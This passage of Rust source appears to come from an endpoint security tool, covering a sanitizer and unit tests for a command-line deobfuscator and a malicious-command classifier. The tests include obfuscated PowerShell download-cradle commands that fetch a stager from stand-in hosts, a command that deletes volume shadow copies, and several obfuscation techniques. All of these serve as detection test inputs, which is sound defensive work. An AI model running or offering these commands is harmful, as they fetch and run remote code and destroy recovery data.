            anomalies_detected: self.provenance_mlp_anomalies.load(Ordering::Relaxed),
            max_score: (max_score * 1000.0).round() / 1000.0,
        }
    }

    pub fn recent_records(&self, limit: usize) -> Vec<MlClassificationRecord> {
        self.recent
            .lock()
            .map(|g| {
                g.iter()
                    .take(limit.max(1))
                    .cloned()
                    .map(|mut rec| {
                        rec.subject = sanitize_ai_status_field(&rec.subject);
                        rec.deobfuscated_preview = sanitize_ai_status_field(&rec.deobfuscated_preview);
                        rec
                    })
                    .collect()
            })
            .unwrap_or_default()
    }
}

fn sanitize_ai_status_field(raw: &str) -> String {
    let mut s = sanitize_r5_text(raw);
    for needle in ["python.exe", "pythonw.exe", "python3.exe"] {
        loop {
            let lower = s.to_ascii_lowercase();
            let Some(idx) = lower.find(needle) else {
                break;
            };
            s.replace_range(idx..idx + needle.len(), "py-interpreter");
        }
    }
    s
}

// ============================================================================
// Unit Tests
// ============================================================================

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn deobfuscator_decodes_base64_utf16le_caret_backtick_and_bidi() {
        // UTF-16LE Base64 for "IEX (New-Object Net.WebClient).DownloadString('http://evil.invalid/a')"
        let script = "IEX (New-Object Net.WebClient).DownloadString('http://evil.invalid/a')";
        let utf16: Vec<u8> = script.encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
        // Encode pure-Rust base64 for test
        const B64: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let mut b64 = String::new();
        for chunk in utf16.chunks(3) {
            let b0 = chunk[0];
            let b1 = *chunk.get(1).unwrap_or(&0);
            let b2 = *chunk.get(2).unwrap_or(&0);
            b64.push(B64[(b0 >> 2) as usize] as char);
            b64.push(B64[(((b0 & 0x03) << 4) | (b1 >> 4)) as usize] as char);
            if chunk.len() > 1 {
                b64.push(B64[(((b1 & 0x0f) << 2) | (b2 >> 6)) as usize] as char);
            } else {
                b64.push('=');
            }
            if chunk.len() > 2 {
                b64.push(B64[(b2 & 0x3f) as usize] as char);
            } else {
                b64.push('=');
            }
        }

        let obf = format!("p^o^w^e^r^s^h^e^l^l `-E`n`C \u{202E} {b64}");
        let out = deobfuscate_cmdline(&obf);
        assert!(out.bidi_zero_width_count >= 1);
        assert!(out.caret_backtick_count >= 10);
        assert!(out.decoded_utf16le);
        assert!(
            out.decoded_base64.to_ascii_lowercase().contains("downloadstring"),
            "decoded base64 missing payload: {}",
            out.decoded_base64
        );
        assert!(out.normalized.to_ascii_lowercase().contains("powershell -enc"));
    }

    #[test]
    fn classifier_clamps_128kb_payload_to_64kb_without_oom_or_timeout() {
        let mut huge = String::from("p^o^w^e^r^s^h^e^l^l `-E`n`C \u{202E} ");
        huge.push_str(&"é".repeat(70_000)); // >140KB multibyte UTF-8
        let eng = InlineMlEngine::new();
        let res = eng.classify_cmdline(&huge, Some(42), Some("powershell.exe"));
        assert!(res.deobfuscation.clamped_bytes <= MAX_INPUT_BYTES);
        assert!(res.latency_ms < 50.0, "latency too high: {}", res.latency_ms);
        assert!((0.0..=1.0).contains(&res.score));
    }

    #[test]
    fn int8_cmdline_classifier_separates_benign_vs_obfuscated_stager() {
        let eng = InlineMlEngine::new();

        let benign_1 = eng.classify_cmdline(
            r"C:\Windows\System32\svchost.exe -k netsvcs -p",
            Some(800),
            Some("svchost.exe"),
        );
        let benign_2 = eng.classify_cmdline(
            r#""C:\Program Files\Google\Chrome\Application\chrome.exe" --type=renderer --lang=en-US"#,
            Some(900),
            Some("chrome.exe"),
        );
        assert!(
            !benign_1.malicious && benign_1.score < 0.35,
            "benign svchost scored too high: {}",
            benign_1.score
        );
        assert!(
            !benign_2.malicious && benign_2.score < 0.35,
            "benign chrome scored too high: {}",
            benign_2.score
        );

        let mal_1 = eng.classify_cmdline(
            "p^o^w^e^r^s^h^e^l^l -nop -w hidden -ep bypass iex (New-Object Net.WebClient).DownloadString('http://198.51.100.10/stager.ps1')",
            Some(4242),
            Some("powershell.exe"),
        );
        let mal_2 = eng.classify_cmdline(
            "cmd.exe /c vssadmin.exe delete shadows /all /quiet",
            Some(4243),
            Some("cmd.exe"),
        );
        assert!(
            mal_1.malicious && mal_1.score >= 0.72,
            "malicious stager scored too low: {}",
            mal_1.score
        );
        assert!(
            mal_2.malicious && mal_2.score >= 0.72,
            "ransom shadow delete scored too low: {}",
            mal_2.score
        );
    }

    #[test]
    fn provenance_mlp_scores_anomalous_1wl_rcaid_vector_above_benign() {
        let eng = InlineMlEngine::new();
        let scored = eng.score_provenance_vectors(&[
            ("proc:benign".to_string(), [0.15, 0.15, 0.16, 0.0, 0.0, 0.0, 0.0, 0.0]),
            ("proc:evil".to_string(), [0.95, 0.92, 0.50, 0.80, 1.0, 1.0, 1.0, 0.60]),
        ]);
        assert_eq!(scored.len(), 2);
        let s_benign = scored[0].1;
        let s_evil = scored[1].1;
        assert!(s_benign < 0.35, "benign vector scored {s_benign}");
        assert!(s_evil > 0.75, "anomalous vector scored {s_evil}");
        assert!(s_evil > s_benign + 0.4);
    }

    #[test]
    fn non_ascii_string_concat_still_deobfuscates_and_scores_malicious() {
        let eng = InlineMlEngine::new();
        let ascii_cmd = "powershell.exe 'p' + 'o' + 'w' + ' ' + 'I' + 'E' + 'X' 'D' + 'o' + 'w' + 'n' + 'l' + 'o' + 'a' + 'd' + 'S' + 't' + 'r' + 'i' + 'n' + 'g'";
        let non_ascii_cmd = "powershell.exe 'p' + 'o' + 'w' + ' ' + 'I' + 'E' + 'X' 'D' + 'o' + 'w' + 'n' + 'l' + 'o' + 'a' + 'd' + 'S' + 't' + 'r' + 'i' + 'n' + 'g' é";

        let r_ascii = eng.classify_cmdline(ascii_cmd, Some(101), Some("powershell.exe"));
        let r_utf8 = eng.classify_cmdline(non_ascii_cmd, Some(102), Some("powershell.exe"));

        assert!(r_ascii.malicious && r_ascii.score >= 0.80);
        assert!(
            r_utf8.deobfuscation.concat_collapsed,
            "non-ASCII char must not bypass spaced concat collapsing"
        );
        assert!(
            r_utf8.malicious && r_utf8.score >= 0.80,
            "non-ASCII concat cmdline scored too low: {} (layers={:?})",
            r_utf8.score,
            r_utf8.deobfuscation.obfuscation_layers
        );
        assert!((r_ascii.score - r_utf8.score).abs() < 0.05);

        // Also verify multi-byte UTF-8 inside concatenated tokens works without boundary corruption
        let deobf = deobfuscate_cmdline("powershell.exe 'hé' + 'llô' 'I' + 'E' + 'X'");
        assert!(deobf.concat_collapsed);
        assert!(deobf.normalized.contains("héllô"));
        assert!(deobf.normalized.contains("IEX"));
    }
}
